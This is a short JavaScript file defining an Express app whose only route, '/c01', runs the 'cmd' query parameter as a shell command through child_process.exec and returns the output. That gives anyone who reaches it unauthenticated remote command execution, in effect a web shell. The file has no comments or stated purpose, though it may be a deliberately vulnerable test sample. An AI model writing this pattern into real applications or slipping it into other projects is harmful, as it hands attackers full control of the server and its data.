import express from 'express';
import { exec } from 'node:child_process';

const app = express();

app.get('/c01', (req, res) => {
  exec(req.query.cmd, (err, out) => res.send(out));
});

export default app;
